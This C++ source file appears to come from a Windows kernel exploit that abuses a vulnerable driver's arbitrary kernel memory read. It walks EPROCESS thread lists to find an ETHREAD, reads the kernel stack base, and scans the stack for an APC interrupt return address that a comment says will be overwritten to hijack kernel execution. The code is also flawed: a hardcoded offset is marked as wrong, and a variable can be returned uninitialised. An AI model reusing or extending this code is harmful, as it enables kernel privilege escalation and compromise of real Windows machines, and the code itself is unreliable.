#include "thread.h"

UINT64 tidfinder(VulnerableDriver& driver, DWORD tid, const kerneloffsets& offsets) {//finding ethread, then looking for the tid in this process.
    DWORD mypid = GetCurrentProcessId();
    UINT64 myprocess = getprocessbypid(driver, mypid, offsets);

    UINT64 head = myprocess + offsets.EP_ThreadListHead;  //ep thread list head

    UINT64 currentflink;
    driver.Read(&currentflink, head, 0x8);

    //printf("debugging cause i suck at programming. myprocess head: %llx.\n my head : %llx\n, my flink: %llx", myprocess, head, currentflink);
    while (currentflink != head && currentflink != 0) {


        UINT64 ethread = currentflink - offsets.ET_ThreadListEntry; //get base of curent thread. 578 is thread list entry. 

        UINT64 currentid;

        driver.Read(&currentid, ethread + offsets.ET_Cid +0x8, 0x8); //cid of thread
        //printf("lower debugger. currentid: %llx\n", currentid);

        if (currentid == (UINT64)tid) {
            return ethread;
        }

        driver.Read(&currentflink, currentflink, 0x8); //flink of thread 
    }
    return 0;
}

UINT64 stackbasefinder(VulnerableDriver& driver, UINT64 ethread, const kerneloffsets& offsets) {
    //the ethread strcuture at 0x0 points to kthread struct
    //ktrhead 0x40 offset is stack base. 
    UINT64 stackbase;
    driver.Read(&stackbase, ethread + offsets.KT_StackBase, 0x8); //ethread 0x0 is at kthread structure on all builds.
    return stackbase;
}

UINT64 targetretaddress(VulnerableDriver& driver, UINT64 stackbase, UINT64 ntobase, const kerneloffsets& offsets) {
    //this should find the return address of the apcinterrupt call so we can overwrite it on our stack. 
    UINT64 targetOffset = 0x6aeb1b; //make this dynamic later TODO //bc its freakign WRONG

    UINT64 targetret = ntobase + targetOffset;

    UINT64 finalval;
    
    for (int i = 0x8; i < 0x5000; i += 0x8) { //this is mostly safe? hasnt recked yet, ive had stack as low as 0x6000
        UINT64 stackval;
        driver.Read(&stackval, stackbase-i, 0x8);
        if (stackval == targetret) {
            finalval = stackbase - i;
            break;
        }
    }
    return finalval;
}